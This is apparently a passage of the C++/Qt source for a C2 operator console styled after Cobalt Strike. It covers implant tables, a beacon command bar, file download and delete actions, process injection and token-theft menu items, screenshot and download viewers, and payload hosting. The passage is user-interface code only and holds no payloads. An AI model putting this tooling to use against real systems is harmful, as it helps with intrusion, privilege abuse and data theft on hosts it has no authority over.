        "Click a node to select that implant; the Agents table, command bar\n"
        "and bottom panels follow the selection"));
    graphLayout->addWidget(m_graphView, 1);

    m_rightTabs->addTab(m_graphPane, QStringLiteral("Graph"));

    m_rightTabs->setMovable(true);
    // Each tab also gets its themed × button (registerTabToggle installs
    // it — the stock QTabBar close button paints a fixed grey glyph QSS
    // can't recolour). Clicking one hides the tab; the page stays alive
    // (hidden inside the widget) so the View menu can re-open it. Same
    // treatment for both strips.
    for (int i = 0; i < m_rightTabs->count(); ++i) {
        m_tabOrder.append(m_rightTabs->widget(i));
        m_rightTabs->setTabToolTip(
            i, QStringLiteral("Drag along the bar to reorder. Drag away or right-click to detach."));
        registerTabToggle(m_rightTabs->widget(i), m_rightTabs->tabText(i),
                          m_rightTabs->tabToolTip(i), /*bottom=*/false);
    }
    connect(m_rightTabs->tabBar(), &QTabBar::tabMoved, this, [this]() {
        // Qt has updated the stack. Reorder only the docked slots so floating
        // pages can return in any order without shifting each other.
        int index = 0;
        for (QWidget *&page : m_tabOrder) {
            if (m_rightTabs->indexOf(page) >= 0) {
                page = m_rightTabs->widget(index++);
            }
        }
    });
    m_rightTabs->tabBar()->installEventFilter(this);

    // ---- resizable split: the tab board (agents/jobs/...) on top, the
    // console log strip below, drag the border between them to give
    // either more room (the old fixed 220px console cap is gone).
    auto *layoutSplitter = new QSplitter(Qt::Vertical);
    layoutSplitter->setObjectName(QStringLiteral("layoutSplitter"));
    layoutSplitter->setChildrenCollapsible(false);
    layoutSplitter->addWidget(m_rightTabs);

    // ---- bottom pane: the console log, the implant's filesystem browser
    // and its process tree share the strip as tabs (Cobalt Strike keeps
    // its viewers down here too). The panel border comes from the
    // consolePane QSS rule; the tab widget itself frames nothing.
    auto *consolePane = new QWidget;
    consolePane->setObjectName(QStringLiteral("consolePane"));
    auto *consolePaneLayout = new QVBoxLayout(consolePane);
    consolePaneLayout->setContentsMargins(4, 4, 4, 4);
    consolePaneLayout->setSpacing(4);

    m_bottomTabs = new QTabWidget;
    m_bottomTabs->setObjectName(QStringLiteral("bottomTabs"));

    auto *consoleTab = new QWidget;
    auto *consoleRow = new QHBoxLayout(consoleTab);
    consoleRow->setContentsMargins(0, 0, 0, 0);
    m_console = new QPlainTextEdit;
    m_console->setObjectName(QStringLiteral("console"));
    m_console->setReadOnly(true);
    m_console->setMaximumBlockCount(5000);
    m_console->setMinimumHeight(100);
    // Log-level dropdown beside the log: Info (default) keeps the console
    // to operator interactions and their results; Debug adds the implant
    // telemetry (check-ins, task lifecycle pings).
    m_logLevelBox = new QComboBox;
    m_logLevelBox->setObjectName(QStringLiteral("logLevel"));
    m_logLevelBox->addItem(QStringLiteral("Info"), kLogInfo);
    m_logLevelBox->addItem(QStringLiteral("Debug"), kLogDebug);
    m_logLevelBox->setToolTip(QStringLiteral(
        "Log level\n"
        "Info:  your commands, their results, server confirmations, errors\n"
        "Debug: + implant telemetry (check-ins, task lifecycle)"));
    connect(m_logLevelBox, QOverload<int>::of(&QComboBox::currentIndexChanged),
            this,
            [this](int) {
                m_logLevel = m_logLevelBox->currentData().toInt();
                renderConsole();
            });
    consoleRow->addWidget(m_console, 1);
    consoleRow->addWidget(m_logLevelBox, 0, Qt::AlignTop);
    m_bottomTabs->addTab(consoleTab, QStringLiteral("Console"));
    m_consolePage = consoleTab; // the graph's "open console" targets this page

    // Filesystem browser: one enum_dir task per folder, on demand.
    m_filesBrowser = new FilesBrowser;
    m_filesBrowser->setObjectName(QStringLiteral("filesBrowser"));
    m_bottomTabs->addTab(m_filesBrowser, QStringLiteral("Files"));
    connect(m_filesBrowser, &FilesBrowser::fetchDir, this,
            &MainWindow::onFetchDir);
    // File-list right-click actions route through the command bar's
    // machinery (echo + dispatch memory + beacon-style result rendering)
    // on the implant the Files tab shows.
    connect(m_filesBrowser, &FilesBrowser::downloadFile, this,
            [this](const QString &, const QString &path) {
                runCommandLine(QStringLiteral("download %1").arg(path));
            });
    connect(m_filesBrowser, &FilesBrowser::deleteFile, this,
            [this](const QString &, const QString &path) {
                runCommandLine(QStringLiteral("del %1").arg(path));
            });
    connect(m_filesBrowser, &FilesBrowser::catFile, this,
            [this](const QString &, const QString &path) {
                runCommandLine(QStringLiteral("cat %1").arg(path));
            });
    connect(m_filesBrowser, &FilesBrowser::uploadFile, this,
            [this](const QString &, const QString &remoteDir) {
                onFilesUpload(remoteDir);
            });

    // Process hierarchy from the implant's ps output.
    m_processTree = new ProcessTree;
    m_processTree->setObjectName(QStringLiteral("processTree"));
    m_bottomTabs->addTab(m_processTree, QStringLiteral("Processes"));
    connect(m_processTree, &ProcessTree::refreshRequested, this, [this]() {
        runCommandLine(QStringLiteral("ps"));
    });
    // Right-click → "Inject" submenu on a process row: the tree emits the
    // technique + the row's pid; the dialog prefills the target.
    connect(m_processTree, &ProcessTree::injectRequested, this,
            &MainWindow::quickActionInject);
    // Right-click → "Steal Token" on a process row: duplicate that
    // process's token into the implant's vault.
    connect(m_processTree, &ProcessTree::stealTokenRequested, this,
            &MainWindow::quickActionStealToken);
    // Right-click → "Kill" on a process row: terminate that process.
    connect(m_processTree, &ProcessTree::killRequested, this,
            &MainWindow::quickActionKillProcess);

    // Screenshots tab: a gallery of every capture the selected implant
    // has taken (completed screenshot tasks). Agent-scoped like Jobs;
    // refreshed on selection and live as new captures land. Lives in
    // the bottom tab bar next to Processes.
    m_screenshotsViewer = new ScreenshotsViewer;
    m_screenshotsViewer->setObjectName(QStringLiteral("screenshotsViewer"));
    m_bottomTabs->addTab(m_screenshotsViewer, QStringLiteral("Screenshots"));
    connect(m_screenshotsViewer, &ScreenshotsViewer::refreshRequested, this,
            [this]() {
                if (!m_selectedAgentId.isEmpty()) {
                    m_api.listScreenshots(m_selectedAgentId);
                }
            });

    // Downloads tab: every file the selected implant has pulled with the
    // `download` task (the server's `downloads` table). Agent-scoped like
    // Screenshots; refreshed on selection and live as new downloads land.
    // Saving a row streams the stored bytes to the chosen local path.
    m_downloadsViewer = new DownloadsViewer;
    m_downloadsViewer->setObjectName(QStringLiteral("downloadsViewer"));
    m_bottomTabs->addTab(m_downloadsViewer, QStringLiteral("Downloads"));
    connect(m_downloadsViewer, &DownloadsViewer::refreshRequested, this,
            [this]() {
                if (!m_selectedAgentId.isEmpty()) {
                    m_api.listDownloads(m_selectedAgentId);
                }
            });
    connect(m_downloadsViewer, &DownloadsViewer::saveRequested, this,
            &MainWindow::saveDownload);

    // Bottom strip tabs carry the same themed × button; the separator
    // keeps the View menu grouped (main-strip toggles above, bottom below).
    m_viewMenu->addSeparator();
    for (int i = 0; i < m_bottomTabs->count(); ++i) {
        m_bottomTabOrder.append(m_bottomTabs->widget(i));
        registerTabToggle(m_bottomTabs->widget(i), m_bottomTabs->tabText(i),
                          m_bottomTabs->tabToolTip(i), /*bottom=*/true);
    }

    consolePaneLayout->addWidget(m_bottomTabs);

    layoutSplitter->addWidget(consolePane);
    layoutSplitter->setStretchFactor(0, 3); // tabs keep the bulk of the room
    layoutSplitter->setStretchFactor(1, 1);
    root->addWidget(layoutSplitter, 1);

    // ---- command bar along the very bottom: appears when an implant is
    // selected, Cobalt Strike beacon-console style (prompt + typeable line;
    // up/down recalls history, tab completes the command name).
    m_commandBar = new QWidget;
    m_commandBar->setObjectName(QStringLiteral("commandBar"));
    auto *commandLayout = new QHBoxLayout(m_commandBar);
    commandLayout->setContentsMargins(6, 4, 6, 4);
    m_commandPrompt = new QLabel(QStringLiteral("BEACON >"));
    m_commandPrompt->setObjectName(QStringLiteral("commandPrompt"));
    m_commandEdit = new QLineEdit;
    m_commandEdit->setObjectName(QStringLiteral("commandEdit"));
    m_commandEdit->setPlaceholderText(QStringLiteral(
        "type a command — help lists them; up/down = history, tab = complete"));
    m_commandEdit->installEventFilter(this);
    commandLayout->addWidget(m_commandPrompt);
    commandLayout->addWidget(m_commandEdit, 1);
    m_commandBar->setVisible(false);
    root->addWidget(m_commandBar);

    setCentralWidget(central);

    // One spacing value for every status-bar item keeps the counts, server
    // identity, optional hosting state, and transient messages aligned.
    statusBar()->layout()->setSpacing(6);

    // ---- status line, LEFT-anchored: cached collection counts, connection
    // state, payload-hosting state, then transient messages — all plain
    // addWidget() widgets laid out left-to-right, never QStatusBar::showMessage.
    // Qt hides every non-permanent widget while a temporary showMessage() is up
    // (hideOrShow), which would hide these labels behind "connect first"-style
    // notices; routing messages through the message label below keeps everything
    // visible at all times. The counts label is updated in place as each cached
    // collection arrives, without a show/hide cycle.
    m_countsLabel = new QLabel;
    m_countsLabel->setObjectName(QStringLiteral("statusCounts"));
    m_countsLabel->setToolTip(QStringLiteral("Cached server collection counts"));
    statusBar()->addWidget(m_countsLabel);
    updateStatusCounts();

    // The connection string ("user - server:port", filled in at login
    // — the old host/port/token connection bar is gone, the login
    // dialog knows the server), green while the event hub is
    // connected, red once it drops. The colour rides a dynamic
    // property the QSS keys off (theme.cpp QLabel#connStatus).
    m_connLabel = new QLabel(QStringLiteral("disconnected"));
    m_connLabel->setObjectName(QStringLiteral("connStatus"));
    m_connLabel->setProperty("connected", false);
    m_connLabel->setToolTip(QStringLiteral(
        "Server connection\n"
        "user - server:port\n"
        "green: event hub connected · red: disconnected "
        "(the WebSocket reconnects automatically)"));
    statusBar()->addWidget(m_connLabel);

    // Payload hosting indicator, sitting right next to the connection
    // label: "| PldSrv: On" while the second HTTP surface is serving,
    // hidden when it's off (cyan per the QSS — one accent step off the
    // connection label's green so the two read as siblings). The full
    // endpoint is in the tooltip; visibility is driven by
    // updateHostingStatusLabel.
    m_hostingServerLabel = new QLabel;
    m_hostingServerLabel->setObjectName(QStringLiteral("hostingServer"));
    m_hostingServerLabel->hide();
    statusBar()->addWidget(m_hostingServerLabel);

    // Transient messages land HERE (left of nothing, right of the
    // labels): a stretch-1 widget so the pair above keeps a fixed
    // position while long messages truncate at the window edge.
    m_statusMessage = new QLabel;
    m_statusMessage->setObjectName(QStringLiteral("statusMessage"));
    m_statusMessage->setWordWrap(false);
    statusBar()->addWidget(m_statusMessage, 1);
}

// ------------------------------------------------------------------ menu bar

void MainWindow::buildMenuBar()
{
    QMenuBar *bar = menuBar();

    QMenu *fileMenu = bar->addMenu(QStringLiteral("&File"));
    auto *connectAction = fileMenu->addAction(QStringLiteral("&Connect"));
    connectAction->setToolTip(QStringLiteral(
        "Reconnect with the credentials from the login dialog "
        "(the WebSocket reconnects on its own)"));
    connect(connectAction, &QAction::triggered, this, &MainWindow::connectToServer);
    fileMenu->addSeparator();
    auto *exitAction = fileMenu->addAction(QStringLiteral("E&xit"));
    connect(exitAction, &QAction::triggered, this, &MainWindow::close);

    QMenu *editMenu = bar->addMenu(QStringLiteral("&Edit"));
    auto *clearLogAction = editMenu->addAction(QStringLiteral("Clear &log"));
    clearLogAction->setToolTip(QStringLiteral(
        "Clears the console buffers (general log and every implant's log)"));
    connect(clearLogAction, &QAction::triggered, this, [this]() {
        m_generalLog.clear();
        m_agentLogs.clear();
        renderConsole();
    });

    // View: one checkable toggle per tab, registered as each tab is built
    // (registerTabToggle). Checked = docked in its strip; unchecking it (or
    // the tab's × button) hides it, re-checking re-docks it at its slot.
    m_viewMenu = bar->addMenu(QStringLiteral("&View"));
}

void MainWindow::registerTabToggle(QWidget *page, const QString &title,
                                   const QString &tip, bool bottom)
{
    TabToggle entry;
    entry.page = page;
    entry.title = title;
    entry.tip = tip;
    entry.bottom = bottom;
    // One themed × button per page for its whole life: closing the tab
    // parks the button (hidden inside the bar), re-docking re-attaches
    // this very one — no deletions, no duplicates, no stale glyphs.
    entry.closeButton = makeTabCloseButton(page);
    QTabWidget *tabs = bottom ? m_bottomTabs : m_rightTabs;
    if (tabs->indexOf(page) >= 0) {
        tabs->tabBar()->setTabButton(tabs->indexOf(page), QTabBar::RightSide,
                                     entry.closeButton);
    }
    entry.action = m_viewMenu->addAction(title);
    entry.action->setCheckable(true);
    entry.action->setChecked(true);
    entry.action->setToolTip(QStringLiteral(
        "Show or hide the \"%1\" tab — re-open a closed tab from here").arg(title));
    connect(entry.action, &QAction::triggered, this, [this, page, bottom]() {
        QTabWidget *tabs = bottom ? m_bottomTabs : m_rightTabs;
        if (tabs->indexOf(page) >= 0) {
            hideTab(page);
        } else {
            showTab(page);
        }
    });
    m_tabToggles.append(entry);
}

// Qt 6.12's QTabBar::removeTab deleteLater()s the removed tab's custom
// side widgets, so a tab's × button must be unhooked before the tab goes
// away: setTabButton(index, pos, nullptr) hides the button and clears the
// tab's pointer without deleting it. The button stays a hidden child of
// the bar (parked) until re-docking re-attaches it.
static QToolButton *parkTabCloseButton(QTabWidget *tabs, int index)
{
    auto *button = qobject_cast<QToolButton *>(
        tabs->tabBar()->tabButton(index, QTabBar::RightSide));
    tabs->tabBar()->setTabButton(index, QTabBar::RightSide, nullptr);
    return button;
}

// The themed × for a tab: same treatment as the title bar's window
// buttons — a text glyph the QSS colours (the stock close button paints
// a fixed grey pixmap QSS can't reach). One per page, created by
// registerTabToggle; clicking hides the tab, the View menu re-opens it.
QToolButton *MainWindow::makeTabCloseButton(QWidget *page)
{
    auto *button = new QToolButton;
    button->setObjectName(QStringLiteral("tabCloseButton"));
    button->setText(QStringLiteral("×"));
    button->setFocusPolicy(Qt::NoFocus);
    button->setAutoRaise(true);
    button->setAccessibleName(QStringLiteral("Close tab"));
    button->setToolTip(QStringLiteral("Close tab\n(the View menu re-opens it)"));
    connect(button, &QToolButton::clicked, this, [this, page]() {
        hideTab(page);
    });
    return button;
}

// Closes a tab: drops it from its strip but keeps the page alive (hidden
// inside the tab widget) so the View toggle can re-open it. Same mechanic
// detach uses, minus the floating window. The × button is parked (hidden
// inside the bar) before the tab is removed; re-docking re-attaches it.
void MainWindow::hideTab(QWidget *page)
{
    if (m_rightTabs->indexOf(page) >= 0) {
        const int index = m_rightTabs->indexOf(page);
        parkTabCloseButton(m_rightTabs, index);
        m_rightTabs->removeTab(index);
    } else if (m_bottomTabs->indexOf(page) >= 0) {
        const int index = m_bottomTabs->indexOf(page);
        parkTabCloseButton(m_bottomTabs, index);
        m_bottomTabs->removeTab(index);
    } else {
        return; // already hidden, or floating in its own window
    }
    updateTabToggles();
}

// Re-docks a hidden tab at its original slot in its strip and selects it.
// The slot is computed from the dock-order list exactly like detach's
// re-dock callback, so re-opened tabs land back where they were. Also the
// entry point for the quick actions: a viewer that was closed comes back.
void MainWindow::showTab(QWidget *page)
{
    for (const TabToggle &entry : m_tabToggles) {
        if (entry.page != page) {
            continue;
        }
        QTabWidget *tabs = entry.bottom ? m_bottomTabs : m_rightTabs;
        if (tabs->indexOf(page) >= 0) {
            tabs->setCurrentWidget(page); // already docked: just select it
            return;
        }
        const QList<QWidget *> &order =
            entry.bottom ? m_bottomTabOrder : m_tabOrder;
        int target = 0;
        for (QWidget *prior : order) {
            if (prior == page) {
                break;
            }
            if (tabs->indexOf(prior) >= 0) {
                ++target;
            }
        }
        tabs->insertTab(target, page, entry.title);
        tabs->setTabToolTip(target, entry.tip);
        tabs->tabBar()->setTabButton(target, QTabBar::RightSide,
                                     entry.closeButton); // the page's own ×
        tabs->setCurrentWidget(page);
        updateTabToggles();
        return;
    }
}

// Keeps the View menu's check states in sync with the strips: checked =
// the tab is docked (closed or floating in a window both uncheck it).
void MainWindow::updateTabToggles()
{
    for (const TabToggle &entry : m_tabToggles) {
        QTabWidget *tabs = entry.bottom ? m_bottomTabs : m_rightTabs;
        entry.action->setChecked(tabs->indexOf(entry.page) >= 0);
    }
}

// ---------------------------------------------------------- detachable panes

// Hosts *pane* in a floating window with a small header (title + Dock
// button). The *reattach* callback puts the pane back where it came from;
// it runs from eventFilter's Close handling, so both closing the window
// and pressing Dock re-dock the pane first (WA_DeleteOnClose then
// destroys the empty window — the pane was re-parented away before that).
QWidget *MainWindow::spawnDetachedWindow(QWidget *pane, const QString &title,
                                         std::function<void()> reattach)
{
    auto *win = new QWidget(nullptr, Qt::Window);
    win->setWindowTitle(title);
    win->setAttribute(Qt::WA_DeleteOnClose);

    auto *layout = new QVBoxLayout(win);
    layout->setContentsMargins(6, 6, 6, 6);

    auto *dockButton = new QPushButton(QStringLiteral("Dock"));
    dockButton->setObjectName(QStringLiteral("detachDockButton"));
    dockButton->setToolTip(QStringLiteral(
        "Back into the main window\n(closing this window re-docks too)"));
    applyWindowFrame(win, dockButton);
    layout->addWidget(pane, 1);
    // A tab page torn out of the QTabWidget stack stays explicitly hidden
    // (removeTab hid it); clear that flag or the floating window renders
    // just the header. Harmless for panes that were already visible.
    pane->show();

    connect(dockButton, &QPushButton::clicked, win, [win]() { win->close(); });
    m_detachedPanes.insert(win, reattach);
    win->installEventFilter(this);

    win->resize(pane->size().expandedTo(QSize(560, 400)));
    win->show();
    return win;
}

void MainWindow::handleTabMouse(QMouseEvent *mouse)
{
    if (mouse->button() != Qt::LeftButton) {
        return;
    }

    auto *bar = m_rightTabs->tabBar();
    const QPoint pos = mouse->position().toPoint();
    if (mouse->type() == QEvent::MouseButtonPress) {
        // The index can change during a drag, so remember the page itself.
        m_pressedTab = m_rightTabs->widget(bar->tabAt(pos));
        return;
    }

    QWidget *page = m_pressedTab;
    m_pressedTab = nullptr;
    // Allow a little vertical drift and horizontal drags past the last tab.
    const int margin = QApplication::startDragDistance();
    const QRect strip(0, 0, m_rightTabs->width(), bar->height());
    if (!page || strip.adjusted(-margin, -margin, margin, margin).contains(pos)) {
        return;
    }

    // Let QTabBar finish the drag before removing the tab.
    const QPoint drop = mouse->globalPosition().toPoint();
    QTimer::singleShot(0, this, [this, page, drop]() {
        auto *win = detachTabAt(m_rightTabs->indexOf(page));
        auto *screen = QApplication::screenAt(drop);
        if (!win || !screen) {
            return;
        }

        const QRect area = screen->availableGeometry();
        const QSize frame = win->frameSize() - win->size();
        win->resize(win->size().boundedTo(area.size() - frame));
        const QSize size = win->frameSize().boundedTo(area.size());
        win->move(qBound(area.left(), drop.x() - size.width() / 2,
                         area.right() - size.width() + 1),
                  qBound(area.top(), drop.y(), area.bottom() - size.height() + 1));
    });
}

QWidget *MainWindow::detachTabAt(int index)
{
    QWidget *page = m_rightTabs->widget(index);
    if (!page) {
        return nullptr;
    }
    const QString title = m_rightTabs->tabText(index);
    const QString tip = m_rightTabs->tabToolTip(index);
    // removeTab drops the tab but leaves the page alive (hidden inside the
    // widget's internal stack); re-parenting it out detaches it fully. The
    // × button is parked (unhooked, hidden) first so removeTab doesn't
    // delete it, and carried into the re-dock callback.
    auto *button = parkTabCloseButton(m_rightTabs, index);
    m_rightTabs->removeTab(index);
    page->setParent(nullptr);
    updateTabToggles(); // floating = unchecked in the View menu
    return spawnDetachedWindow(page, title, [this, page, title, tip, button]() {
        int target = 0;
        for (QWidget *prior : m_tabOrder) {
            if (prior == page) {
                break;
            }
            if (m_rightTabs->indexOf(prior) >= 0) {
                ++target;
            }
        }
        m_rightTabs->insertTab(target, page, title);
        m_rightTabs->setTabToolTip(target, tip);
        m_rightTabs->tabBar()->setTabButton(target, QTabBar::RightSide,
                                            button); // the page's own ×
        m_rightTabs->setCurrentIndex(target);
        updateTabToggles(); // re-docked = checked again
    });
}

// ---------------------------------------------------------------- connection

void MainWindow::applyLogin(const QUrl &url, const QString &username,
                            const QString &apiKey)
{
    m_host = url.host();
    m_port = url.port();
    m_apiToken = apiKey;
    // The status-bar label IS the connection string now: "user -
    // server:port". Its colour carries the state (updateConnectionState
    // flips it red the moment a connect attempt starts, green once the
    // hub answers).
    m_connLabel->setText(QStringLiteral("%1 - %2:%3")
                             .arg(username, m_host)
                             .arg(m_port));
    updateStatusMessageLayout();
    connectToServer();
}

// Recolours the status-bar connection label: green while the event hub
// is connected, red once it drops. The QSS colours key off the dynamic
// "connected" property, so the label is re-polished on every change to
// make the selector re-evaluate.
void MainWindow::updateConnectionState(bool connected)
{
    if (!m_connLabel) {
        return;
    }
    m_connLabel->setProperty("connected", connected);
    m_connLabel->style()->unpolish(m_connLabel);
    m_connLabel->style()->polish(m_connLabel);
    m_connLabel->update();
}

void MainWindow::connectToServer()
{
    // The login dialog validated the URL/port and handed out the key;
    // an empty host/token just means nobody has logged in yet. The one
    // pre-login guard: standard guard tier (uicommon.h policy), its own
    // "log in first" wording rather than the guards' "connect first".
    if (m_host.isEmpty() || m_apiToken.isEmpty()) {
        showStatusMessage(QStringLiteral("log in first"), kStatusGuardMs);
        return;
    }

    m_api.setEndpoint(m_host, m_port, m_apiToken);
    m_ws.start(m_host, m_port, m_apiToken);
    appendConsole(QStringLiteral("connecting to %1:%2").arg(m_host).arg(m_port));
    refreshAgents();
    refreshListeners();
    refreshPayloads();
    refreshBofs();
    refreshDotnets();
    // Payload hosting settings (the Payloads tab's status label + the
    // context menu's URL copy build from them).
    m_api.fetchHosting();
    // Seed the Event log tab with the server's persisted audit history
    // (logins, task completions); live events stream in over the hub.
    m_api.listEvents(QString(), 200);
}

// ------------------------------------------------------------------- agents

void MainWindow::refreshAgents()
{
    if (!m_api.isConfigured()) {
        return;
    }
    m_api.listAgents();
}

void MainWindow::scheduleAgentRefresh()
{
    m_agentRefreshTimer.start();
}

void MainWindow::scheduleTaskRefresh()
{
    m_taskRefreshTimer.start();
}

void MainWindow::schedulePayloadRefresh()
{
    m_payloadRefreshTimer.start();
}

void MainWindow::scheduleBofRefresh()
{
    m_bofRefreshTimer.start();
}

void MainWindow::scheduleDotnetRefresh()
{
    m_dotnetRefreshTimer.start();
}

// "Last seen" column text: how long ago an implant checked in, as a
// compact counter ("12s", "3m 42s", "5h 12m", "2d 3h"). updateAgents-
// SeenAges() recomputes it every second; the adjacent "Last seen date"
// column carries the absolute timestamp.
static QString formatSeenAge(const QDateTime &seenUtc, const QDateTime &nowUtc)
{
    const qint64 secs = qMax<qint64>(0, seenUtc.msecsTo(nowUtc) / 1000);
    if (secs < 60) {
        return QStringLiteral("%1s").arg(secs);
    }
    if (secs < 3600) {
        return QStringLiteral("%1m %2s").arg(secs / 60).arg(secs % 60);
    }
    if (secs < 86400) {
        return QStringLiteral("%1h %2m").arg(secs / 3600).arg((secs % 3600) / 60);
    }
    return QStringLiteral("%1d %2h").arg(secs / 86400).arg((secs % 86400) / 3600);
}

// Row wash for elevated implants: the theme's neon pink (#ff71ce)
// diluted to ~18% over the table base (#101021) — same hue as the
// accents elsewhere, muted enough for a whole-row background.
static const QColor kElevatedRowTint(0x3b, 0x21, 0x40);

void MainWindow::populateAgentsTable(const QJsonArray &agents)
{
    // id -> name for the Listener column (same cached listener rows the
    // generate dialog reads). The server nulls agents.listener_id when its
    // listener is deleted, so a null here means "no channel attributed";
    // a stale cache falls back to the raw id (mirrors the Payloads tab).
    QHash<QString, QString> listenerNames;
    for (const QJsonValue &value : m_listeners) {
        const QJsonObject listener = value.toObject();
        listenerNames.insert(listener.value(QStringLiteral("id")).toString(),
                             listener.value(QStringLiteral("name")).toString());
    }

    // id -> display label for the Via column (pivot parent attribution):
    // the parent's hostname, falling back to its name when the record has
    // not been initialized yet. Built over the WHOLE list first so a
    // parent row that arrives after its child still resolves.
    QHash<QString, QString> agentLabels;
    for (const QJsonValue &value : agents) {
        const QJsonObject agent = value.toObject();
        const QString hostname = agent.value(QStringLiteral("hostname")).toString();
        agentLabels.insert(agent.value(QStringLiteral("id")).toString(),
                          hostname.isEmpty()
                              ? agent.value(QStringLiteral("name")).toString()
                              : hostname);
    }

    m_agentsTable->setSortingEnabled(false);
    m_agentsTable->blockSignals(true);
    m_agentsTable->setRowCount(static_cast<int>(agents.size()));

    int row = 0;
    for (const QJsonValue &value : agents) {
        const QJsonObject agent = value.toObject();
        const QString id = agent.value(QStringLiteral("id")).toString();

        // Elevated context: os_info.integrity is the integrity level of
        // the implant's process token, re-collected at startup and by
        // sysinfo tasks. High/System counts as elevated — the same
        // definition as the graph's privileged shield badge
        // (graphview.cpp). Absent until the agent first checks in.
        const QJsonObject osInfo = agent.value(QStringLiteral("os_info")).toObject();
        const QString integrity =
            osInfo.value(QStringLiteral("integrity")).toString();
        const bool elevated =
            integrity.compare(QLatin1String("High"), Qt::CaseInsensitive) == 0 ||
            integrity.compare(QLatin1String("System"), Qt::CaseInsensitive) == 0;

        auto *idItem = new QTableWidgetItem(id);
        idItem->setData(Qt::UserRole, id);
        // The little computer badge in the left-most column: standard
        // beacon, or the privileged variant with its lightning bolt.
        idItem->setIcon(QIcon(elevated
                                  ? QStringLiteral(":/assets/beacon_computer_privileged.svg")
                                  : QStringLiteral(":/assets/beacon_computer.svg")));
        m_agentsTable->setItem(row, 0, idItem);
        m_agentsTable->setItem(row, 1,
                               new QTableWidgetItem(agent.value(QStringLiteral("name")).toString()));
        m_agentsTable->setItem(row, 2,
                               new QTableWidgetItem(agent.value(QStringLiteral("status")).toString()));
        m_agentsTable->setItem(row, 3,
                               new QTableWidgetItem(agent.value(QStringLiteral("hostname")).toString()));
        m_agentsTable->setItem(row, 4,
                               new QTableWidgetItem(agent.value(QStringLiteral("username")).toString()));
        auto *elevatedItem = new QTableWidgetItem(
            elevated ? QStringLiteral("yes") : QStringLiteral("-"));
        elevatedItem->setToolTip(
            integrity.isEmpty() || integrity == QLatin1String("-")
                ? QStringLiteral("integrity not reported — the implant has "
                                 "not checked in yet")
                : QStringLiteral("token integrity of the implant's process: %1%2")
                      .arg(integrity,
                           elevated ? QStringLiteral(" (privileged)")
                                    : QString()));
        m_agentsTable->setItem(row, 5, elevatedItem);
        m_agentsTable->setItem(row, 6,
                               new QTableWidgetItem(agent.value(QStringLiteral("ip")).toString()));
        // The listener this implant beacons to. Null = no channel
        // attributed (never bound, or its listener was deleted); an id
        // missing from the cache shows raw until the next listener refresh.
        const QJsonValue listenerId = agent.value(QStringLiteral("listener_id"));
        const QString listenerIdStr =
            listenerId.isNull() || listenerId.isUndefined()
                ? QString()
                : listenerId.toString();
        m_agentsTable->setItem(
            row, 7,
            new QTableWidgetItem(listenerIdStr.isEmpty()
                                     ? QStringLiteral("-")
                                     : listenerNames.value(listenerIdStr,
                                                           listenerIdStr)));
        // The process the implant runs inside of. Exe implants report
        // themselves; manual-map (bin) payloads report the host loader
        // (e.g. rundll32.exe). Comes from the os_info blob attached to
        // every check-in; absent until the agent first checks in.
        const QString exePath = osInfo.value(QStringLiteral("exe")).toString();
        QString procName;
        if (!exePath.isEmpty()) {
            const int slash = exePath.lastIndexOf(QLatin1Char('\\'));
            procName = slash >= 0 ? exePath.mid(slash + 1) : exePath;
        }
        auto *procItem = new QTableWidgetItem(procName.isEmpty() ? QStringLiteral("-")
                                                                 : procName);
        if (!exePath.isEmpty()) {
            procItem->setToolTip(exePath);
        }
        m_agentsTable->setItem(row, 8, procItem);
        // The implant's process id, from the same os_info blob. "-"
        // until the agent first checks in.
        const QJsonValue pidVal = osInfo.value(QStringLiteral("pid"));
        m_agentsTable->setItem(
            row, 9,
            new QTableWidgetItem(pidVal.isDouble()
                                     ? QString::number(pidVal.toInt())
                                     : QStringLiteral("-")));
        // NULL last_seen means provisioned but never checked in yet. The
        // counter column shows the live age; the timestamp rides along in
        // the item so updateAgentsSeenAges() can recompute it every
        // second without another server round trip.
        const QJsonValue lastSeen = agent.value(QStringLiteral("last_seen"));
        const QDateTime seenUtc =
            lastSeen.isNull() ? QDateTime()
                              : QDateTime::fromString(lastSeen.toString(),
                                                      Qt::ISODate);
        auto *seenItem = new QTableWidgetItem(
            seenUtc.isValid()
                ? formatSeenAge(seenUtc, QDateTime::currentDateTimeUtc())
                : QStringLiteral("(pending)"));
        if (seenUtc.isValid()) {
            seenItem->setData(Qt::UserRole, seenUtc);
        }
        m_agentsTable->setItem(row, 10, seenItem);
        // The counter's absolute counterpart: when exactly the implant
        // was last seen, in the operator's local time.
        m_agentsTable->setItem(
            row, 11,
            new QTableWidgetItem(seenUtc.isValid()
                                     ? seenUtc.toLocalTime().toString(
                                           QStringLiteral("yyyy-MM-dd HH:mm:ss"))
                                     : QStringLiteral("-")));
        m_agentsTable->setItem(row, 12, new QTableWidgetItem(
                                            QString::number(agent.value(QStringLiteral("sleep")).toInt())));
        m_agentsTable->setItem(row, 13, new QTableWidgetItem(QString::number(
                                            agent.value(QStringLiteral("pending_tasks")).toInt())));
        // Beacon->beacon pivot attribution: the parent whose listener
        // relayed this implant's first check-in. "-" = direct connection;
        // a stale cache (parent row not in this list) falls back to the
        // raw id, mirroring the Listener column.
        const QJsonValue parentId = agent.value(QStringLiteral("parent_agent_id"));
        const QString parentIdStr =
            parentId.isNull() || parentId.isUndefined() ? QString()
                                                        : parentId.toString();
        m_agentsTable->setItem(
            row, 14,
            new QTableWidgetItem(parentIdStr.isEmpty()
                                     ? QStringLiteral("-")
                                     : agentLabels.value(parentIdStr, parentIdStr)));
        // Elevated rows get the whole row washed in the muted pink —
        // the neon accent diluted onto the table base, so the tint
        // reads as "this one is special" without fighting the text.
        if (elevated) {
            for (int col = 0; col < m_agentsTable->columnCount(); ++col) {
                if (QTableWidgetItem *item = m_agentsTable->item(row, col)) {
                    item->setBackground(kElevatedRowTint);
                }
            }
        }
        row++;
    }

    m_agentsTable->blockSignals(false);
    m_agentsTable->setSortingEnabled(true);

    // Restore the selection across refreshes.
    if (!m_selectedAgentId.isEmpty()) {
        for (int r = 0; r < m_agentsTable->rowCount(); r++) {
            if (m_agentsTable->item(r, 0) &&
                m_agentsTable->item(r, 0)->data(Qt::UserRole).toString() == m_selectedAgentId) {
                m_agentsTable->setCurrentCell(r, 0);
                break;
            }
        }
    }
}

void MainWindow::updateAgentsSeenAges()
{
    // Recompute the "Last seen" counters from the timestamps populate
    // stored in each row's item. The setText guard skips pointless
    // dataChanged events on ticks where nothing changed (pending rows).
    // When the counter column IS the sort column, Qt's re-sort-on-data-
    // change makes rows trade places as ages cross over — expected
    // behaviour when sorting by age; any other sort column is stable.
